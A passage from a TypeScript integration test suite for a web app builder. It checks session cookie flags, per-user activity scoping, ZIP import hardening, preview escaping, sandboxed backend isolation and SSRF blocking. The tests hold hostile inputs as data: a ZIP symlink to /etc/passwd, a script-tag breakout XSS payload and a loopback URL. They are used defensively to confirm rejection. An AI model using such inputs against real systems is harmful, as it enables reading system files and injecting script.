        fallbackProviderKeyId: 'key_platform_gemini',
        fallbackModelId: 'gemini-2.5-flash',
      },
    });
    assert.equal(patchPlatRes.status, 200);
    assert.equal((patchPlatRes.json.user as { fallbackProviderKeyId: string }).fallbackProviderKeyId, 'key_platform_gemini');

    // Switch fallback to BYOK key then delete it -> orphaned refs cleared to null
    await apiJson('/api/auth/profile', {
      method: 'PATCH',
      token,
      body: {
        fallbackProviderKeyId: groqKeyId,
        fallbackModelId: 'llama-3.3-70b-versatile',
      },
    });
    const delKeyRes = await apiJson(`/api/providers/keys/${groqKeyId}`, { method: 'DELETE', token });
    assert.equal(delKeyRes.status, 200);

    const meRes = await apiJson('/api/auth/session', { token });
    assert.equal(meRes.status, 200);
    const meUser = meRes.json.user as {
      defaultProviderKeyId: string | null;
      defaultModelId: string | null;
      fallbackProviderKeyId: string | null;
      fallbackModelId: string | null;
    };
    assert.equal(meUser.defaultProviderKeyId, null);
    assert.equal(meUser.defaultModelId, null);
    assert.equal(meUser.fallbackProviderKeyId, null);
    assert.equal(meUser.fallbackModelId, null);
  } finally {
    if (prevGeminiKey === undefined) delete process.env.GEMINI_API_KEY;
    else process.env.GEMINI_API_KEY = prevGeminiKey;
  }
});

test('Session cookie defaults to SameSite=Lax (no Partitioned/sessionToken), enables SameSite=None; Partitioned only when CARMEN_EMBEDDED=1, and scopes /api/activity + deployments', async () => {
  resetRateLimitsForTest();

  // 1) Default non-embedded HTTPS request -> SameSite=Lax, no Partitioned, no sessionToken in JSON (S4)
  const regRes = await fetch(`${baseUrl}/api/auth/register`, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'X-Forwarded-Proto': 'https',
    },
    body: JSON.stringify({
      email: 'session.activity.usera@gmail.com',
      password: 'password123',
      name: 'User A',
    }),
  });
  assert.equal(regRes.status, 201);
  const setCookieHeader = regRes.headers.get('set-cookie') || '';
  assert.match(setCookieHeader, /carmen_session=/);
  assert.match(setCookieHeader, /SameSite=Lax/i);
  assert.doesNotMatch(setCookieHeader, /Partitioned/i);
  const cookiePair = setCookieHeader.split(';')[0];
  const tokenA = extractSessionCookieToken(regRes.headers);
  assert.ok(tokenA.length > 20);

  const regBody = (await regRes.json()) as { user: { id: string }; sessionToken?: string };
  assert.equal(regBody.sessionToken, undefined);
  const userAId = regBody.user.id;

  // 2) Reload simulation: Cookie-only request (no Authorization header) must identify User A without leaking sessionToken
  const sessionReloadRes = await fetch(`${baseUrl}/api/auth/session`, {
    headers: { Cookie: cookiePair },
  });
  assert.equal(sessionReloadRes.status, 200);
  const sessionReloadJson = (await sessionReloadRes.json()) as { user: { id: string } | null; sessionToken?: string | null };
  assert.equal(sessionReloadJson.user?.id, userAId);
  assert.equal(sessionReloadJson.sessionToken, undefined);

  // 2b) Embedded mode (CARMEN_EMBEDDED=1) opts into SameSite=None; Partitioned on HTTPS + JSON sessionToken
  const prevEmbedded = process.env.CARMEN_EMBEDDED;
  process.env.CARMEN_EMBEDDED = '1';
  try {
    const embLogin = await fetch(`${baseUrl}/api/auth/login`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-Forwarded-Proto': 'https',
      },
      body: JSON.stringify({
        email: 'session.activity.usera@gmail.com',
        password: 'password123',
      }),
    });
    assert.equal(embLogin.status, 200);
    const embCookie = embLogin.headers.get('set-cookie') || '';
    assert.match(embCookie, /SameSite=None/i);
    assert.match(embCookie, /Partitioned/i);
    const embJson = (await embLogin.json()) as { sessionToken?: string };
    assert.ok(typeof embJson.sessionToken === 'string' && embJson.sessionToken.length > 20);
  } finally {
    if (prevEmbedded === undefined) delete process.env.CARMEN_EMBEDDED;
    else process.env.CARMEN_EMBEDDED = prevEmbedded;
  }

  // 2c) AI Studio cross-site preview iframe host (ais-dev-*.run.app over HTTPS) auto-enables embedded cookies + token,
  // while CARMEN_EMBEDDED=0 explicitly disables it
  const prevEmbedded2 = process.env.CARMEN_EMBEDDED;
  delete process.env.CARMEN_EMBEDDED;
  try {
    const aisLogin = await fetch(`${baseUrl}/api/auth/login`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-Forwarded-Proto': 'https',
        'X-Forwarded-Host': 'ais-dev-demo123.asia-northeast1.run.app',
      },
      body: JSON.stringify({
        email: 'session.activity.usera@gmail.com',
        password: 'password123',
      }),
    });
    assert.equal(aisLogin.status, 200);
    const aisCookie = aisLogin.headers.get('set-cookie') || '';
    assert.match(aisCookie, /SameSite=None/i);
    assert.match(aisCookie, /Partitioned/i);
    const aisJson = (await aisLogin.json()) as { sessionToken?: string };
    assert.ok(typeof aisJson.sessionToken === 'string' && aisJson.sessionToken.length > 20);

    process.env.CARMEN_EMBEDDED = '0';
    const disabledLogin = await fetch(`${baseUrl}/api/auth/login`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-Forwarded-Proto': 'https',
        'X-Forwarded-Host': 'ais-dev-demo123.asia-northeast1.run.app',
      },
      body: JSON.stringify({
        email: 'session.activity.usera@gmail.com',
        password: 'password123',
      }),
    });
    assert.equal(disabledLogin.status, 200);
    const disabledCookie = disabledLogin.headers.get('set-cookie') || '';
    assert.match(disabledCookie, /SameSite=Lax/i);
    assert.doesNotMatch(disabledCookie, /Partitioned/i);
    const disabledJson = (await disabledLogin.json()) as { sessionToken?: string };
    assert.equal(disabledJson.sessionToken, undefined);
  } finally {
    if (prevEmbedded2 === undefined) delete process.env.CARMEN_EMBEDDED;
    else process.env.CARMEN_EMBEDDED = prevEmbedded2;
  }

  // 2d) Plain HTTP login on LAN/VPS IP even when NODE_ENV=production & APP_URL=https://localhost
  // MUST NOT set Secure cookie flag (otherwise browsers silently drop the cookie and bounce back with 401)
  const prevNodeEnv = process.env.NODE_ENV;
  const prevAppUrl = process.env.APP_URL;
  process.env.NODE_ENV = 'production';
  process.env.APP_URL = 'https://localhost';
  try {
    const httpLanLogin = await fetch(`${baseUrl}/api/auth/login`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Origin: 'http://192.168.1.50:3000',
        'X-Forwarded-Host': '192.168.1.50:3000',
      },
      body: JSON.stringify({
        email: 'session.activity.usera@gmail.com',
        password: 'password123',
      }),
    });
    assert.equal(httpLanLogin.status, 200);
    const httpLanCookie = httpLanLogin.headers.get('set-cookie') || '';
    assert.match(httpLanCookie, /HttpOnly/i);
    assert.match(httpLanCookie, /SameSite=Lax/i);
    assert.doesNotMatch(httpLanCookie, /;\s*Secure(?:;|$)/i, 'Plain HTTP LAN/VPS login must not set Secure cookie');
  } finally {
    if (prevNodeEnv === undefined) delete process.env.NODE_ENV;
    else process.env.NODE_ENV = prevNodeEnv;
    if (prevAppUrl === undefined) delete process.env.APP_URL;
    else process.env.APP_URL = prevAppUrl;
  }

  // 2e) Any iframe sending X-Carmen-Embedded: 1 on login receives SameSite=None; Partitioned (on HTTPS) + sessionToken,
  // *.scf.usercontent.com auto-enables embedded mode, AND GET /api/auth/session never leaks sessionToken via spoofed header
  const prevEmbedded3 = process.env.CARMEN_EMBEDDED;
  delete process.env.CARMEN_EMBEDDED;
  try {
    const iframeLogin = await fetch(`${baseUrl}/api/auth/login`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-Forwarded-Proto': 'https',
        'X-Carmen-Embedded': '1',
      },
      body: JSON.stringify({
        email: 'session.activity.usera@gmail.com',
        password: 'password123',
      }),
    });
    assert.equal(iframeLogin.status, 200);
    const iframeCookie = iframeLogin.headers.get('set-cookie') || '';
    assert.match(iframeCookie, /SameSite=None/i);
    assert.match(iframeCookie, /Partitioned/i);
    const iframeJson = (await iframeLogin.json()) as { sessionToken?: string };
    assert.ok(typeof iframeJson.sessionToken === 'string' && iframeJson.sessionToken.length > 20);

    // Spoofing X-Carmen-Embedded: 1 against GET /api/auth/session on a normal host must NOT expose HttpOnly cookie token
    const spoofedSessionRes = await fetch(`${baseUrl}/api/auth/session`, {
      headers: {
        Cookie: cookiePair,
        'X-Forwarded-Proto': 'https',
        'X-Carmen-Embedded': '1',
      },
    });
    assert.equal(spoofedSessionRes.status, 200);
    const spoofedSessionJson = (await spoofedSessionRes.json()) as { user: { id: string } | null; sessionToken?: string };
    assert.equal(spoofedSessionJson.user?.id, userAId);
    assert.equal(spoofedSessionJson.sessionToken, undefined, 'S4: GET /api/auth/session must not leak token from client header');

    // *.scf.usercontent.com HTTPS preview host auto-enables embedded cookies + token
    const scfLogin = await fetch(`${baseUrl}/api/auth/login`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-Forwarded-Proto': 'https',
        'X-Forwarded-Host': 'demo-preview.scf.usercontent.com',
      },
      body: JSON.stringify({
        email: 'session.activity.usera@gmail.com',
        password: 'password123',
      }),
    });
    assert.equal(scfLogin.status, 200);
    const scfCookie = scfLogin.headers.get('set-cookie') || '';
    assert.match(scfCookie, /SameSite=None/i);
    const scfJson = (await scfLogin.json()) as { sessionToken?: string };
    assert.ok(typeof scfJson.sessionToken === 'string' && scfJson.sessionToken.length > 20);
  } finally {
    if (prevEmbedded3 === undefined) delete process.env.CARMEN_EMBEDDED;
    else process.env.CARMEN_EMBEDDED = prevEmbedded3;
  }

  const meReloadRes = await fetch(`${baseUrl}/api/auth/me`, {
    headers: { Cookie: cookiePair },
  });
  assert.equal(meReloadRes.status, 200);
  const meReloadJson = (await meReloadRes.json()) as { user: { id: string } };
  assert.equal(meReloadJson.user.id, userAId);

  // 3) Create project and deployment for User A and another project for User B
  const projARes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Alpha Tracker', type: 'web' },
  });
  assert.equal(projARes.status, 201);
  const projAId = String((projARes.json.project as { id: string }).id);

  await asyncDb.run(
    `INSERT INTO deployments (id, project_id, target, status, deployment_url, project_name, logs_json)
     VALUES ('dep_act_a', ?, 'self-hosted', 'ready', 'https://alpha.example.com', 'alpha-tracker', '[]')`,
    projAId
  );

  const userBReg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'session.activity.userb@gmail.com', password: 'password123', name: 'User B' },
  });
  assert.equal(userBReg.status, 201);
  const tokenB = userBReg.cookieToken;
  const projBRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenB,
    body: { name: 'Secret Beta Project', type: 'web' },
  });
  assert.equal(projBRes.status, 201);

  // 4) /api/activity must contain User A's edits, deployments, and creations, and zero User B projects
  const actARes = await apiJson('/api/activity', { token: tokenA });
  assert.equal(actARes.status, 200);
  const recentA = actARes.json.recentActivity as Array<{ kind: string; projectId: string; projectName: string }>;
  const logA = actARes.json.activityLog as Array<{ kind: string; projectId: string; projectName: string }>;

  assert.equal(recentA.some((item) => item.projectId === projAId && item.kind === 'edit'), true);
  assert.equal(recentA.some((item) => item.projectId === projAId && item.kind === 'deployment'), true);
  assert.equal(recentA.some((item) => item.projectName === 'Secret Beta Project'), false);

  assert.equal(logA.some((item) => item.projectId === projAId && item.kind === 'project'), true);
  assert.equal(logA.some((item) => item.projectName === 'Secret Beta Project'), false);

  // 5) Workspace payload includes deployments array for the current project Activity tab
  const wsARes = await apiJson(`/api/projects/${projAId}/workspace`, { token: tokenA });
  assert.equal(wsARes.status, 200);
  const wsDeployments = wsARes.json.deployments as Array<{ id: string; target: string }>;
  assert.equal(Array.isArray(wsDeployments), true);
  assert.equal(wsDeployments.some((d) => d.id === 'dep_act_a' && d.target === 'self-hosted'), true);

  // 6) Logout invalidates the cookie session so reload returns { user: null }
  const logoutRes = await fetch(`${baseUrl}/api/auth/logout`, {
    method: 'POST',
    headers: { Cookie: cookiePair, 'X-Forwarded-Proto': 'https' },
  });
  assert.equal(logoutRes.status, 200);
  const afterLogoutRes = await fetch(`${baseUrl}/api/auth/session`, {
    headers: { Cookie: cookiePair },
  });
  assert.equal(afterLogoutRes.status, 200);
  const afterLogoutJson = (await afterLogoutRes.json()) as { user: unknown };
  assert.equal(afterLogoutJson.user, null);
});

test('ZIP importer rejects symlinks and oversized file counts without creating orphaned project rows', async () => {
  resetRateLimitsForTest();

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'ziphardening@example.com', password: 'password123', name: 'Zip Hardener' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;
  const userId = String((reg.json.user as { id: string }).id);

  // 1) Archive containing a symlink entry must be rejected
  const symZip = new JSZip();
  symZip.file('app/index.html', '<h1>Hi</h1>');
  symZip.file('app/escape', '/etc/passwd', { unixPermissions: 0o120777 });
  const symBuf = await symZip.generateAsync({ type: 'nodebuffer', platform: 'UNIX' });

  const symRes = await apiJson('/api/projects/import-zip', {
    method: 'POST',
    token,
    body: { name: 'Symlink Zip', type: 'web', zipBase64: symBuf.toString('base64') },
  });
  assert.equal(symRes.status, 400);
  assert.match(String(symRes.json.error || ''), /symlink/i);

  // 2) Archive exceeding MAX_IMPORT_FILES (2000) must be rejected explicitly
  const manyZip = new JSZip();
  for (let i = 0; i < 2005; i += 1) {
    manyZip.file(`many/file_${i}.txt`, 'x');
  }
  const manyBuf = await manyZip.generateAsync({ type: 'nodebuffer' });
  const manyRes = await apiJson('/api/projects/import-zip', {
    method: 'POST',
    token,
    body: { name: 'Too Many Files', type: 'web', zipBase64: manyBuf.toString('base64') },
  });
  assert.equal(manyRes.status, 400);
  assert.match(String(manyRes.json.error || ''), /2000/);

  const userProjects = await asyncDb.all<{ id: string }>('SELECT id FROM projects WHERE user_id = ?', userId);
  assert.equal(userProjects.length, 0, 'Failed ZIP imports must leave zero project rows behind');
});

test('Preview error HTML and runtime bridge escape script close tags and do not leak tokens', async () => {
  const { injectPreviewRuntimeBridge, renderPreviewErrorHtml } = await import('./runtime/preview');

  const payload = '</script><script>alert(1)</script>';
  const errHtml = renderPreviewErrorHtml({
    projectId: `prj_${payload}`,
    token: `tok_${payload}`,
    status: 403,
    title: `Title ${payload}`,
    message: `Msg ${payload}`,
    code: 'INVALID_TOKEN',
  });

  assert.equal(errHtml.includes('alert(1)</script>'), false);
  assert.equal(errHtml.includes('tok_'), false);
  assert.ok(errHtml.includes('\\u003c/script\\u003e'));

  const bridged = injectPreviewRuntimeBridge(
    '<!doctype html><html><head></head><body><h1>OK</h1></body></html>',
    `prj_${payload}`,
    'secret_preview_token_must_not_leak',
    '/preview/prj/',
    {
      bridgeNonce: 'abcdef0123456789',
      parentOrigin: 'https://app.carmen.example',
      cspMeta: "default-src https://app.carmen.example/preview/prj/; connect-src https://app.carmen.example/preview/prj/; object-src 'none'",
      baseTagHref: 'https://app.carmen.example/preview/prj/',
    }
  );
  assert.equal(bridged.includes('secret_preview_token_must_not_leak'), false);
  assert.equal(bridged.includes('ev.source!==window.parent'), true);
  assert.equal(bridged.includes('ev.origin!==PARENT_ORIGIN'), true);
  assert.equal(bridged.includes('d.bridgeNonce!==NONCE'), true);
  assert.equal(bridged.includes('https://app.carmen.example'), true);
  assert.equal(bridged.includes("postMessage(payload,'*')"), false, 'Must use explicit parentOrigin instead of wildcard *');
});

test('Full-stack project (client/index.html + server/index.ts + schema.sql) resolves preview & architecture and /api/health reports PG compatibility', async () => {
  resetRateLimitsForTest();

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'fullstack@example.com', password: 'password123', name: 'Fullstack Dev' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;

  // S2: Public health exposes only { ok }; authenticated health exposes full PG compatibility metadata
  const publicHealth = await apiJson('/api/health');
  assert.equal(publicHealth.status, 200);
  assert.deepEqual(publicHealth.json, { ok: true });

  const healthRes = await apiJson('/api/health', { token });
  assert.equal(healthRes.status, 200);
  const dbInfo = healthRes.json.database as Record<string, unknown>;
  assert.equal(dbInfo.driver, 'postgres');
  assert.equal(dbInfo.postgresSchemaReady, true);
  assert.equal(dbInfo.postgresCompatibilityReady, true);
  assert.equal(dbInfo.pgDriverInstalled, true);

  const created = await apiJson('/api/projects', {
    method: 'POST',
    token,
    body: { name: 'Bolt Clone Fullstack', type: 'web' },
  });
  assert.equal(created.status, 201);
  const projectId = String((created.json.project as { id: string }).id);

  // Replace root index.html with a client/ + server/ + shared/ + schema.sql full-stack layout
  const delRoot = await apiJson(`/api/projects/${projectId}/files?path=index.html`, {
    method: 'DELETE',
    token,
  });
  assert.equal(delRoot.status, 200);

  const fullstackFiles: Array<[string, string]> = [
    [
      'client/index.html',
      '<!doctype html><html><head><title>Fullstack App</title></head><body><div id="root"></div><script type="module" src="/src/main.ts"></script></body></html>',
    ],
    [
      'client/src/main.ts',
      'import { GREETING } from "../../shared/constants"; console.log(GREETING);',
    ],
    ['shared/constants.ts', 'export const GREETING = "Hello Fullstack";'],
    ['server/index.ts', 'export const startServer = () => ({ ok: true });'],
    ['schema.sql', 'CREATE TABLE IF NOT EXISTS projects_meta (id INTEGER PRIMARY KEY, title TEXT NOT NULL);'],
  ];

  for (const [filePath, content] of fullstackFiles) {
    const put = await apiJson(`/api/projects/${projectId}/files`, {
      method: 'PUT',
      token,
      body: { path: filePath, content },
    });
    assert.equal(put.status, 200);
  }

  const pHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token });
  assert.equal(pHealth.status, 200);
  const report = pHealth.json.health as Record<string, unknown>;
  assert.equal(report.healthy, true);
  assert.equal(report.status, 'running');
  assert.equal(report.hasIndexHtml, true);
  const arch = report.architecture as Record<string, unknown>;
  assert.equal(arch.stackKind, 'fullstack-custom-backend');
  assert.equal(arch.frontendEntry, 'client/index.html');
  assert.equal(arch.backendEntry, 'server/index.ts');
  assert.equal(arch.hasSchemaSql, true);

  const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token });
  assert.equal(tokRes.status, 200);
  const previewTok = String(tokRes.json.token);

  const previewHtml = await fetch(`${baseUrl}/preview/${projectId}/index.html`, {
    headers: { 'X-Carmen-Preview-Token': previewTok },
  });
  assert.equal(previewHtml.status, 200);
  const body = await previewHtml.text();
  assert.match(body, /Hello Fullstack/);
});

test('F-09 Full-stack backend runtime executes TS backend in OS isolation, serves preview reverse proxy + SQLite DB, restarts, cleans up on delete, and isolates projects & secrets', async () => {
  resetRateLimitsForTest();
  const prevMasterKey = process.env.CARMEN_MASTER_KEY;
  process.env.CARMEN_MASTER_KEY = 'carmen-test-master-key-32-chars-minimum-secret';
  try {

  const isPidAlive = (pid: number): boolean => {
    try {
      process.kill(pid, 0);
      return true;
    } catch {
      return false;
    }
  };
  const waitForPidDead = async (pid: number, timeoutMs = 1000): Promise<boolean> => {
    const deadline = Date.now() + timeoutMs;
    while (Date.now() < deadline) {
      if (!isPidAlive(pid)) return true;
      await new Promise((r) => setTimeout(r, 25));
    }
    return !isPidAlive(pid);
  };

  // Register User A & User B
  const regA = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'backend-a@example.com', password: 'password123', name: 'Backend Owner A' },
  });
  assert.equal(regA.status, 201);
  const tokenA = regA.cookieToken;

  const regB = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'backend-b@example.com', password: 'password123', name: 'Backend Owner B' },
  });
  assert.equal(regB.status, 201);
  const tokenB = regB.cookieToken;

  const projA = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Fullstack Todo API A', type: 'web' },
  });
  assert.equal(projA.status, 201);
  const idA = String((projA.json.project as { id: string }).id);

  const projB = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenB,
    body: { name: 'Fullstack Isolation B', type: 'web' },
  });
  assert.equal(projB.status, 201);
  const idB = String((projB.json.project as { id: string }).id);

  // Save a project-specific env var on A to verify sanitized project env forwarding
  const envRes = await apiJson(`/api/projects/${idA}/env`, {
    method: 'POST',
    token: tokenA,
    body: { key: 'APP_TAG', value: 'alpha-tag-77' },
  });
  assert.equal(envRes.status, 201);

  // Full-stack project A: client/index.html + shared/contract.ts + server/index.ts (node:http + node:sqlite)
  const filesA: Array<[string, string]> = [
    [
      'package.json',
      JSON.stringify({
        name: 'fullstack-todo-a',
        version: '1.0.0',
        scripts: { start: 'node server/index.ts' },
      }),
    ],
    [
      'shared/contract.ts',
      `export interface TodoItem { id: number; title: string; done: number; }\nexport const API_VERSION = 'v1-initial';\n`,
    ],
    [
      'client/index.html',
      '<!doctype html><html><head><title>Todo Fullstack</title></head><body><h1>Todo App</h1><script>fetch("./api/health").then(r=>r.json())</script></body></html>',
    ],
    [
      'server/index.ts',
      `import http from 'node:http';
import fs from 'node:fs';
import { DatabaseSync } from 'node:sqlite';
import { API_VERSION } from '../shared/contract';

const dbPath = process.env.SQLITE_DB_PATH || './data/app.db';
const sdb = new DatabaseSync(dbPath);
sdb.exec('CREATE TABLE IF NOT EXISTS items (id INTEGER PRIMARY KEY AUTOINCREMENT, title TEXT NOT NULL, done INTEGER NOT NULL DEFAULT 0)');

const server = http.createServer((req, res) => {
  const url = new URL(req.url || '/', 'http://127.0.0.1');
  res.setHeader('Content-Type', 'application/json');

  if (req.method === 'GET' && url.pathname === '/api/health') {
    let dataDirVisible = false;
    try {
      const entries = fs.readdirSync('/app/applet/data');
      dataDirVisible = entries.includes('carmen.db') || entries.includes('sandboxes');
    } catch {
      dataDirVisible = false;
    }
    res.statusCode = 200;
    res.end(JSON.stringify({
      ok: true,
      version: API_VERSION,
      appTag: process.env.APP_TAG || null,
      hasMasterKey: Boolean(process.env.CARMEN_MASTER_KEY),
      hasSessionSecret: Boolean(process.env.SESSION_SECRET),
      hasGeminiKey: Boolean(process.env.GEMINI_API_KEY),
      dataDirVisible,
      port: process.env.PORT,
    }));
    return;
  }

  if (req.method === 'GET' && url.pathname === '/api/items') {
    const rows = sdb.prepare('SELECT id, title, done FROM items ORDER BY id ASC').all();
    res.statusCode = 200;
    res.end(JSON.stringify({ items: rows }));
    return;
  }

  if (req.method === 'POST' && url.pathname === '/api/items') {
    let raw = '';
    req.on('data', (c) => { raw += c.toString('utf8'); });
    req.on('end', () => {
      const parsed = JSON.parse(raw || '{}');
      const title = String(parsed.title || '').trim();
      if (!title) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: 'title required' }));
        return;
      }
      const info = sdb.prepare('INSERT INTO items (title, done) VALUES (?, 0)').run(title);
      res.statusCode = 201;
      res.end(JSON.stringify({ id: Number(info.lastInsertRowid), title, done: 0 }));
    });
    return;
  }

  res.statusCode = 404;
  res.end(JSON.stringify({ error: 'Not found' }));
});

const port = Number(process.env.PORT || 4000);
server.listen(port, '127.0.0.1', () => {
  console.log('Backend listening on', port);
});
`,
    ],
  ];

  // Remove default root index.html so client/index.html is used
  await apiJson(`/api/projects/${idA}/files?path=index.html`, { method: 'DELETE', token: tokenA });
  for (const [p, content] of filesA) {
    const put = await apiJson(`/api/projects/${idA}/files`, {
      method: 'PUT',
      token: tokenA,
      body: { path: p, content },
    });
    assert.equal(put.status, 200);
  }

  // Full-stack project B running concurrently for port/UID/workspace isolation check
  await apiJson(`/api/projects/${idB}/files`, {
    method: 'PUT',
    token: tokenB,
    body: { path: 'secret_b.txt', content: 'USER_B_CONFIDENTIAL_DATA' },
  });
  await apiJson(`/api/projects/${idB}/files`, {
    method: 'PUT',
    token: tokenB,
    body: {
      path: 'server/index.js',
      content: `const http = require('node:http');
const srv = http.createServer((req, res) => {
  res.setHeader('Content-Type', 'application/json');
  res.end(JSON.stringify({ owner: 'project-b', port: process.env.PORT }));
});
srv.listen(Number(process.env.PORT), '127.0.0.1');
`,
    },
  });

  // 1) Check preview-health starts runnable backend and verifies HTTP health
  const healthA = await apiJson(`/api/projects/${idA}/preview-health`, { token: tokenA });
  assert.equal(healthA.status, 200);
  const reportA = healthA.json.health as {
    healthy: boolean;
    status: string;
    backend?: { status: string; pid: number; port: number; healthy: boolean; restartCount: number };
  };
  assert.equal(reportA.healthy, true);
  assert.equal(reportA.status, 'running');
  assert.equal(reportA.backend?.status, 'running');
  assert.equal(reportA.backend?.healthy, true);
  const pidA1 = Number(reportA.backend?.pid);
  const portA1 = Number(reportA.backend?.port);
  assert.ok(pidA1 > 0 && isPidAlive(pidA1), 'Backend PID must be a real live OS process');
  assert.ok(portA1 >= 41000, 'Backend must receive a unique internal port');

  // 2) Reverse proxy GET + POST + SQLite DB persistence through token-scoped preview URL
  const tokResA = await apiJson(`/api/projects/${idA}/preview-token`, { token: tokenA });
  assert.equal(tokResA.status, 200);
  const pTokA = String(tokResA.json.token);

  const pHeadersA = { 'X-Carmen-Preview-Token': pTokA };
  const proxyHealth = await fetch(`${baseUrl}/preview/${idA}/api/health`, { headers: pHeadersA });
  assert.equal(proxyHealth.status, 200);
  const proxyHealthJson = (await proxyHealth.json()) as Record<string, unknown>;
  assert.equal(proxyHealthJson.ok, true);
  assert.equal(proxyHealthJson.version, 'v1-initial');
  assert.equal(proxyHealthJson.appTag, 'alpha-tag-77');
  assert.equal(proxyHealthJson.hasMasterKey, false, 'Backend child must NOT inherit CARMEN_MASTER_KEY');
  assert.equal(proxyHealthJson.hasSessionSecret, false, 'Backend child must NOT inherit SESSION_SECRET');
  assert.equal(proxyHealthJson.hasGeminiKey, false, 'Backend child must NOT inherit GEMINI_API_KEY');
  assert.equal(proxyHealthJson.dataDirVisible, false, 'Host DATA_DIR must be masked inside OS sandbox');

  const postItem = await fetch(`${baseUrl}/preview/${idA}/api/items`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', ...pHeadersA },
    body: JSON.stringify({ title: 'Verify real backend SQLite' }),
  });
  assert.equal(postItem.status, 201);
  const createdItem = (await postItem.json()) as { id: number; title: string };
  assert.equal(createdItem.title, 'Verify real backend SQLite');

  const getItems = await fetch(`${baseUrl}/preview/${idA}/api/items`, { headers: pHeadersA });
  assert.equal(getItems.status, 200);
  const listBeforeRestart = (await getItems.json()) as { items: Array<{ id: number; title: string }> };
  assert.equal(listBeforeRestart.items.length, 1);
  assert.equal(listBeforeRestart.items[0].title, 'Verify real backend SQLite');

  // 3) Start Project B concurrently & enforce cross-project IDOR + distinct ports/PIDs
  const startB = await apiJson(`/api/projects/${idB}/backend/start`, { method: 'POST', token: tokenB });
  assert.equal(startB.status, 200);
  const backendB = startB.json.backend as { pid: number; port: number; status: string };
  assert.equal(backendB.status, 'running');
  assert.notEqual(backendB.port, portA1);
  assert.notEqual(backendB.pid, pidA1);

  const crossControl = await apiJson(`/api/projects/${idA}/backend/restart`, { method: 'POST', token: tokenB });
  assert.equal(crossControl.status, 404);
  const crossProxy = await fetch(`${baseUrl}/preview/${idA}/api/items`, {
    headers: { Authorization: `Bearer ${tokenB}` },
  });
  assert.equal(crossProxy.status, 403);

  // 4) Restart backend A -> new PID, restartCount increments, SQLite DB data survives
  const restartA = await apiJson(`/api/projects/${idA}/backend/restart`, { method: 'POST', token: tokenA });
  assert.equal(restartA.status, 200);
  const restartedBackend = restartA.json.backend as { pid: number; restartCount: number; status: string };
  assert.equal(restartedBackend.status, 'running');
  assert.ok(restartedBackend.pid > 0 && restartedBackend.pid !== pidA1);
  assert.ok(restartedBackend.restartCount >= 1);
  assert.equal(await waitForPidDead(pidA1), true, 'Old PID must be terminated after restart');

  const getItemsAfter = await fetch(`${baseUrl}/preview/${idA}/api/items`, { headers: pHeadersA });
  assert.equal(getItemsAfter.status, 200);
  const listAfterRestart = (await getItemsAfter.json()) as { items: Array<{ title: string }> };
  assert.equal(listAfterRestart.items.length, 1);
  assert.equal(listAfterRestart.items[0].title, 'Verify real backend SQLite');

  // 5) Editing shared/backend file invalidates running backend and serves updated code on next request
  await apiJson(`/api/projects/${idA}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'shared/contract.ts',
      content: `export interface TodoItem { id: number; title: string; done: number; }\nexport const API_VERSION = 'v2-updated';\n`,
    },
  });
  assert.equal(await waitForPidDead(restartedBackend.pid), true, 'File edit must stop stale backend process');

  const afterEditHealth = await fetch(`${baseUrl}/preview/${idA}/api/health`, { headers: pHeadersA });
  assert.equal(afterEditHealth.status, 200);
  const afterEditJson = (await afterEditHealth.json()) as { version: string };
  assert.equal(afterEditJson.version, 'v2-updated');

  const statusNow = await apiJson(`/api/projects/${idA}/backend/status`, { token: tokenA });
  const pidLatest = Number((statusNow.json.backend as { pid: number }).pid);
  assert.ok(pidLatest > 0 && isPidAlive(pidLatest));

  // 6) Stop + Delete project terminates backend process cleanly
  const delA = await apiJson(`/api/projects/${idA}`, { method: 'DELETE', token: tokenA });
  assert.equal(delA.status, 200);
  assert.equal(await waitForPidDead(pidLatest), true, 'Deleting project must kill backend process');

  const delB = await apiJson(`/api/projects/${idB}`, { method: 'DELETE', token: tokenB });
  assert.equal(delB.status, 200);
  assert.equal(await waitForPidDead(backendB.pid), true, 'Deleting Project B must kill its backend process');
  } finally {
    if (prevMasterKey === undefined) delete process.env.CARMEN_MASTER_KEY;
    else process.env.CARMEN_MASTER_KEY = prevMasterKey;
  }
});

test('FASE 4 (F-13, F-14): ephemeral local-only models endpoint and shared-key daily request/token/cost quota metering', async () => {
  resetRateLimitsForTest();
  const prevGeminiKey = process.env.GEMINI_API_KEY;
  const prevMaxReq = process.env.CARMEN_SHARED_KEY_MAX_REQUESTS_PER_DAY;
  const prevMaxCost = process.env.CARMEN_SHARED_KEY_MAX_COST_USD_PER_DAY;

  try {
    const reg = await apiJson('/api/auth/register', {
      method: 'POST',
      body: { email: 'fase4quota@example.com', password: 'password123', name: 'Fase4 Quota' },
    });
    assert.equal(reg.status, 201);
    const token = reg.cookieToken;
    const userId = String((reg.json.user as { id: string }).id);

    // 1) POST /api/providers/models/ephemeral returns manual custom models + blocks private SSRF URLs without DB persistence
    const ssrfEphemeral = await apiJson('/api/providers/models/ephemeral', {
      method: 'POST',
      token,
      body: {
        keyId: 'key_local_ssrf',
        provider: 'custom',
        label: 'Local Custom',
        apiKey: 'sk-local-only-secret-1234',
        baseUrl: 'https://127.0.0.1/v1',
      },
    });
